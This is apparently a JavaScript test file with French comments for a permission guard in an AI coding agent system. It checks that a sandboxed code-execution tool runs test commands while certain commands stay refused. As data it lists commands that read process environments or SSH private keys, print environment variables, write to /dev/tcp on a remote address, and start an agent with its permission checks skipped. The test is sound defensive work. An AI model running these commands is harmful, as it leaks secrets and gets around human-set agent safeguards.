// Point 2 du matin du 01/12 (« ok noyau tout », proposition N1 de docs/propositions-noyau-simu.md) : executer_code tourne
// dans le bac à sable isolé et le serveur le rejuge en « large » ; la liste blanche stricte « hors projet de code » ne s'y
// applique plus. Bash dans le processus de l'agent la garde.
import { spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync, existsSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { tmpdir } from 'node:os';
const ROOT = resolve(fileURLToPath(import.meta.url), '..', '..');
let ok = 0, ko = 0;
const check = (n, c, i = '') => { if (c) { ok++; console.log('OK  ', n); } else { ko++; console.log('ÉCHEC', n, i); } };
mkdirSync(join(ROOT, 'data'), { recursive: true });
const T = mkdtempSync(join(ROOT, 'data', 'essai-noyau-'));
const P = join(T, 'projet'); for (const d of [P, join(T, 'snap'), join(T, 'tmp'), join(T, 'vers')]) mkdirSync(d, { recursive: true });
// Juge un appel d'outil avec le garde réel ; patron = conversation principale, sinon agent ordinaire (shell « large » ou « liste »).
const juger = (tool_name, tool_input, { patron = false, shell = 'large', cwd = P, env = {} } = {}) => {
  const r = spawnSync(process.execPath, [join(ROOT, 'server', 'garde.mjs')], { input: JSON.stringify({ tool_name, tool_input, cwd, session_id: 'essai-noyau', tool_use_id: 'toolu_noyau' + Math.random().toString(36).slice(2) }),
    env: { PATH: process.env.PATH, HOME: process.env.HOME || tmpdir(), JACQUARD_MODE: patron ? 'patron' : '', JACQUARD_PERMISSIONS: patron ? 'auto' : '', JACQUARD_SHELL: shell, JACQUARD_RULES: join(ROOT, 'config', 'regles.yaml'), JACQUARD_DIRS: P, JACQUARD_PROJET_DIR: P, JACQUARD_TMP_DIR: join(T, 'tmp'), TMPDIR: join(T, 'tmp'), JACQUARD_VERSIONS: join(T, 'vers'), JACQUARD_SNAP: join(T, 'snap'), JACQUARD_FIL: 'fil-essai-noyau', JACQUARD_PROJET: 'essai', JACQUARD_LOG: '', JACQUARD_ASKLOG: '', ...env }, encoding: 'utf8', timeout: 60000 });
  let o = {}; try { o = JSON.parse(r.stdout || '{}').hookSpecificOutput || {}; } catch {}
  const d = o.permissionDecision;
  return { classe: r.status !== 0 ? 'erreur' : d === 'deny' ? 'interdit' : d === 'ask' ? 'accord' : 'libre', raison: String(o.permissionDecisionReason || r.stderr || '').slice(0, 400) };
};
const fin = () => { try { rmSync(T, { recursive: true, force: true }); } catch {} console.log(`\n${ok} réussis, ${ko} échecs`); process.exit(ko ? 1 : 0); };
try {
  for (const c of ['pytest -q', 'python -m pytest', 'node --test', 'npm test', "octave --eval 'disp(1)'"]) {
    const e = juger('mcp__jacquard__executer_code', { commande: c }, { shell: 'liste' });
    check(`executer_code « ${c} » hors projet de code : pas refusé par la liste stricte`, e.classe !== 'interdit' && e.classe !== 'erreur', JSON.stringify(e));
    const b = juger('Bash', { command: c }, { shell: 'liste' });
    check(`Bash « ${c} » hors projet de code : toujours refusé (liste stricte)`, b.classe === 'interdit' && /liste blanche/.test(b.raison), JSON.stringify(b));
  }
  // Ce qui ne change pas pour executer_code au crochet : les règles absolues de l'analyse des commandes (communes à Bash).
  for (const c of ['cat /proc/1/environ', 'claude --dangerously-skip-permissions -p x', 'bash -c "echo x > /dev/tcp/1.2.3.4/80"']) {
    const r = juger('mcp__jacquard__executer_code', { commande: c }, { shell: 'liste' });
    check(`executer_code « ${c} » : toujours refusé (règle absolue)`, r.classe === 'interdit', JSON.stringify(r));
  }
  // Le serveur rejuge la commande comme gardeBac (server/index.mjs : Bash, shell large, mode patron, permissions « demander ») :
  // les tests passent, les secrets et l'environnement restent refusés.
  const bac = { patron: true, shell: 'large', env: { JACQUARD_PERMISSIONS: 'demander' } };
  const t = juger('Bash', { command: 'pytest -q' }, bac);
  check('rejugé par le serveur (gardeBac) : pytest -q passe', t.classe !== 'interdit' && t.classe !== 'erreur', JSON.stringify(t));
  for (const c of ['cat ~/.ssh/id_rsa', 'printenv']) {
    const r = juger('Bash', { command: c }, bac);
    check(`rejugé par le serveur (gardeBac) : « ${c} » refusé`, r.classe === 'interdit', JSON.stringify(r));
  }
} catch (e) { ko++; console.log('ERREUR', e.stack || e.message); }
finally { fin(); }
